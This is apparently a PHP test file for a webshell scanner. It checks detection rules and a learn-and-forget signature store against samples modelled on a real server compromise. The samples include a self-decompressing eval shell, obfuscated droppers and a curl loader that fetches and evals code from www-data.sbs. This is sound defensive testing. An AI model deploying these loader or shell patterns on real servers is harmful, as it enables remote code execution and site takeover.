<?php
/**
 * December 2026 compromise: the five new heuristics, and learning.
 *
 * Samples are shaped on files removed from the production server: the
 * self-decompressing shell dropped into 117 accounts, the wpuser.php remote
 * loader, the goto-flattened droppers and the xNcrypt-packed shell. Payloads
 * are inert stand-ins; the structure is what the rules key on.
 */

require_once __DIR__ . '/assert.php';
$ctx = require __DIR__ . '/bootstrap.php';
define('SG_LEARNED_FILE', $ctx['sandbox'] . '/learned/learned-signatures.json');

$work = $ctx['sandbox'] . '/learn-homes/acct/public_html';
@mkdir($work, 0777, true);

function shell_sample(string $a, string $b, string $tail): string {
    return "<?php\n\${$a}='ex'.'it';\$GjSb='st'.'r'.'_repla'.'ce';\$zipq='su'.'bstr';"
         . "\$gyDa='gzuncompr'.'ess';\${$b}='file_'.'get'.'_content'.'s';"
         . "eval(\$gyDa(\$GjSb('xnrkhlcgif','>',\$GjSb('zcmxwubhjv','<',\$zipq(\${$b}( __FILE__ ),-10442)))));\${$a}(0);\n?>\n"
         . $tail;
}
$loader = "<?php\nclass CurlFetcher { public function fetchContent(string \$url) { \$c = curl_init();"
        . " curl_setopt(\$c, CURLOPT_URL, \$url); \$r = curl_exec(\$c); curl_close(\$c); return \$r; } }\n"
        . "class CodeExecutor { private \$f; public function __construct(CurlFetcher \$f) { \$this->f = \$f; }\n"
        . " public function executeCodeFromURL(string \$url): void { \$code = \$this->f->fetchContent(\$url);"
        . " EvaL(\"?>\" . \$code); } }\n"
        . "\$host = getenv('API_HOST') ?: 'www-data.sbs'; \$path = getenv('API_PATH') ?: 'bypass.php';\n"
        . "(new CodeExecutor(new CurlFetcher()))->executeCodeFromURL(\"https://{\$host}/{\$path}\");\n"
        . str_repeat("// padding so the file is not trivially short\n", 4);
$goto   = '<?php goto PNbTf; Dj3gG: $JDEHm .= "\67\x34\x37"; goto G2QCX; CADRF: $JDEHm .= "\141\x32";';
$hexev  = '<?php $x = 1; iB35E: eval("\77\x3e" . daNeX(pack("\x48\x2a", $JDEHm)));';
$xn     = "<?php\n/*\n * Protection by xNcrypt v3.0.0 | xNightR00t\n */\n@ini_set('display_errors',0);";

// Clean code that sits next to these in real installs.
$clean = [
    'plugin header reader' => "<?php\n\$data = file_get_contents(__FILE__); \$h = substr(\$data, 0, 8192);\n",
    'http client'          => "<?php\n\$c = curl_init('https://api.wordpress.org/'); \$r = curl_exec(\$c);\n",
    'template engine'      => "<?php\nfunction render(\$tpl) { ob_start(); eval('?>' . \$tpl); return ob_get_clean(); }\n",
    'goto in a loop'       => "<?php\n\$i = 0;\nstart:\n\$i++;\nif (\$i < 3) goto start;\n",
];

// ── The rules ────────────────────────────────────────────────────────────────
$expect = [
    'shell_self_tail_decompress' => shell_sample('kaXb', 'MUCd', 'BINARYTAIL'),
    'remote_code_loader'         => $loader,
    'eval_encoded_close_tag'     => $hexev,
    'goto_flattened_dropper'     => $goto,
    'xncrypt_packed'             => $xn,
];
foreach ($expect as $rule => $src) {
    $h = Heuristics::evaluate('/home/acct/public_html/x.php', $src);
    t_eq($rule, $h['name'] ?? null, "rule $rule fires on its sample");
    t_eq('critical', $h['severity'] ?? null, "$rule is critical");
}
foreach ($clean as $what => $src) {
    t_eq(null, Heuristics::evaluate('/home/acct/public_html/x.php', $src), "no rule fires on a clean $what");
}

// Extensionless payloads in this attacker's random folders are read; others are not.
t_ok(Heuristics::shouldInspect('/home/a/public_html/s.com/wp-content/im789b2a/b03', 100),
     'an extensionless file in wp-content/im<hex>/ is inspected');
t_ok(Heuristics::shouldInspect('/home/a/public_html/1b9a9/index', 100),
     'an extensionless file in a five-hex folder at a site root is inspected');
t_ok(!Heuristics::shouldInspect('/home/a/public_html/wp-content/uploads/LICENSE', 100),
     'an ordinary extensionless file is still skipped');

// ── Shape ────────────────────────────────────────────────────────────────────
$a = shell_sample('kaXb', 'MUCd', random_bytes(4000));
$b = shell_sample('QwEr', 'ZzTop', random_bytes(4000));
t_ok($a !== $b, 'the two copies differ in names and payload, as the 117 did');
t_eq(LearnedSignatures::shape($a), LearnedSignatures::shape($b),
     'renamed variables and a different packed tail give the same shape');
t_ok(strlen(LearnedSignatures::shape($a)) >= LearnedSignatures::MIN_SHAPE, 'the shell shape is long enough to learn');
t_ok(LearnedSignatures::shape($clean['goto in a loop']) !== LearnedSignatures::shape($goto), 'different code, different shape');

// ── Learning through the real policy path ───────────────────────────────────
Database::setSetting('auto_quarantine', '1');
Database::setSetting('policy_high_action', 'delete');
$scanner = new Scanner();
$record  = new ReflectionMethod('Scanner', 'recordThreat');
if (PHP_VERSION_ID < 80100) { $record->setAccessible(true); }

$first = $work . '/lyTpmRMCaz.php';
file_put_contents($first, $a);
$job = (int) Database::insert('scan_jobs', ['scan_type' => 'full', 'scan_path' => '/home', 'status' => 'running', 'started_at' => time()]);
$record->invoke($scanner, $first, '{HEX}php.webshell.packed.1.UNOFFICIAL', $job);
clearstatcache();
t_ok(!file_exists($first), 'the critical shell was removed by policy, as before');
$rows = LearnedSignatures::all();
t_eq(['exact', 'variant'], array_column($rows, 'kind'), 'and ServerScrub learned it before removing it');

$copy = $work . '/0QYDdtyRRU.php';
file_put_contents($copy, $b);
$m = LearnedSignatures::match($b);
t_eq('variant', explode('.', $m['name'] ?? '')[2] ?? null, 'a renamed copy in another account is matched as a variant');
t_eq('medium', $m['severity'] ?? null, 'a learned match is medium: quarantined with a copy, never deleted outright');
t_eq('exact', explode('.', LearnedSignatures::match($a)['name'] ?? '')[2] ?? null, 'an identical copy is matched exactly');
foreach ($clean as $what => $src) {
    t_eq(null, LearnedSignatures::match($src), "nothing learned matches a clean $what");
}

// Not from its own matches, not from short files.
t_eq([], LearnedSignatures::learn($copy, 'SG.Learned.variant.x'), 'never learns from its own learned match');
file_put_contents($work . '/tiny.php', '<?php eval($x);');
t_eq([], LearnedSignatures::learn($work . '/tiny.php', 'X.webshell'), 'a file too short to trust is not learned');

// Loader: the host it fetches from is learned, common hosts are not.
file_put_contents($work . '/wpuser.php', $loader);
$added = LearnedSignatures::learn($work . '/wpuser.php', 'SG.WP.remote_code_loader');
t_ok(in_array(['kind' => 'ioc', 'value' => 'www-data.sbs'], $added, true), 'the loader\'s server is learned as an indicator');
t_eq([], LearnedSignatures::hosts($clean['http client']), 'a plain HTTP client teaches no host');
$other = "<?php\n\$u = 'https://www-data.sbs/other.php'; \$x = file_get_contents(\$u);\n";
t_eq('ioc', explode('.', LearnedSignatures::match($other)['name'] ?? '')[2] ?? null,
     'a different file that talks to the same server is found');

// The file is what an operator reads.
$json = json_decode((string) file_get_contents(SG_LEARNED_FILE), true);
t_ok(is_array($json) && count($json) >= 3 && isset($json[0]['example'], $json[0]['learned_at']),
     'the learned file records what was learned, from where and when');
if (DIRECTORY_SEPARATOR === '/') t_eq('600', substr(sprintf('%o', fileperms(SG_LEARNED_FILE)), -3), 'and only root can read it')
    ;

// "Not malware" forgets.
$sha = hash('sha256', $loader);
t_ok(LearnedSignatures::forget($sha) >= 2, 'forgetting a source removes every fingerprint taken from it');
t_eq(null, LearnedSignatures::match($other), 'and the indicator no longer matches');
t_ok(LearnedSignatures::match($b) !== null, 'other learned malware is unaffected');

// ── Shakaal's blockers, 3 Dec ────────────────────────────────────────────────
// 1. Malware appended to a real core file must not teach the core file's shape.
$core = "<?php\n/** core */\n";
for ($i = 0; $i < 300; $i++) {
    $core .= "function wp_core_fn_$i(\$arg = null) { if (\$arg === 'x$i') { return array('k' => $i); } return null; }\n";
}
$infected = $core . "\n" . $loader;
file_put_contents($work . '/load.php', $infected);
LearnedSignatures::learn($work . '/load.php', 'SG.WP.remote_code_loader');
t_eq(null, LearnedSignatures::match($core), 'a clean core file is not matched after learning from an infected copy of it');
t_ok(LearnedSignatures::match($infected) !== null, 'the infected copy itself is still matched');

// 2. "Not malware" on a renamed copy forgets the source it was learned from.
$c1 = shell_sample('Aa1', 'Bb1', random_bytes(3000));
$c2 = shell_sample('Cc2', 'Dd2', random_bytes(3000));
file_put_contents($work . '/c1.php', $c1);
LearnedSignatures::learn($work . '/c1.php', 'X.false.positive');
t_ok(LearnedSignatures::match($c2) !== null, 'a renamed copy matches before the verdict');
t_ok(LearnedSignatures::forgetMatching($c2) >= 2, 'clearing the renamed copy forgets what was learned from the original');
t_eq(null, LearnedSignatures::match($c2), 'and the renamed copy no longer matches');
t_eq(null, LearnedSignatures::match($c1), 'nor does the original');

// 4. Strings that look like hosts but are not.
$fake = "<?php \$a = 'php.cgi'; \$b = 'second.microsecond'; \$c = curl_exec(\$x); eval(\$c);";
t_eq([], LearnedSignatures::hosts($fake), 'php.cgi and second.microsecond are not learned as servers');

// 5. A huge string literal still has a shape.
$big = "<?php\n\$p = \"" . str_repeat('A', 300000) . "\";\neval(gzinflate(\$p)); echo 1;\n";
t_ok(LearnedSignatures::shape($big) !== '', 'a 300 KB string literal does not empty the shape');

// ── Fingerprints shipped with the release ───────────────────────────────────
// A server that never saw an attack still knows it; an operator's "not
// malware" on that server suppresses the shipped fingerprint for good.
define('SG_LEARNED_SEED', $ctx['sandbox'] . '/learned/seed.json');
$dropper = fn(string $a, string $b): string => "<?php class _qjt { private static \$" . $a . "; "
    . "public static function _lh(\$" . $b . ") { if (!self::\$" . $a . ") self::_fa(); "
    . "return hex2bin(self::\$" . $a . "[\$" . $b . "]); } private static function _fa() { self::\$" . $a
    . " = ['a1' => '6576616c', 'b2' => '6261736536345f6465636f6465', 'c3' => '__TARGET__']; } }";
$shipped = $dropper('atq', 'yse');
$shipShape = hash('sha256', LearnedSignatures::shape($shipped));
file_put_contents(SG_LEARNED_SEED, json_encode([
    ['kind' => 'variant', 'value' => $shipShape, 'from' => 'operator-confirmed',
     'source_sha256' => str_repeat('a', 64), 'source_shape' => $shipShape],
    ['kind' => 'ioc', 'value' => 'shipped-c2.example', 'from' => 'operator-confirmed',
     'source_sha256' => str_repeat('b', 64), 'source_shape' => ''],
]));
LearnedSignatures::forgetMatching($b);   // clear the locally learned copy of this family first
t_eq('variant', explode('.', LearnedSignatures::match($dropper('zzk', 'qqp'))['name'] ?? '')[2] ?? null,
     'a shipped fingerprint matches on a server that never learned it');
t_ok(LearnedSignatures::match("<?php \$u = 'https://shipped-c2.example/x.php';") !== null,
     'and so does a shipped indicator host');
t_ok(LearnedSignatures::forget(str_repeat('b', 64)) >= 1, 'forgetting a shipped source reports it');
t_eq(null, LearnedSignatures::match("<?php \$u = 'https://shipped-c2.example/x.php';"),
     'and the shipped host no longer matches');
touch(SG_LEARNED_SEED, time() + 5); clearstatcache();
t_eq(null, LearnedSignatures::match("<?php \$u = 'https://shipped-c2.example/x.php';"),
     'even after the release ships the seed file again');
$fresh = $dropper('mmm', 'nnn');
t_ok(LearnedSignatures::forgetMatching($fresh) >= 1, 'not-malware on a shipped variant forgets it');
t_eq(null, LearnedSignatures::match($dropper('rrr', 'ttt')),
     'and other copies of that shape stop matching on this server');
$local = json_decode((string) file_get_contents(SG_LEARNED_FILE), true);
t_ok(count(array_filter($local, fn($r) => ($r['kind'] ?? '') === 'forgotten')) >= 2,
     'the verdicts are kept in this server\'s own file, not in the shipped one');
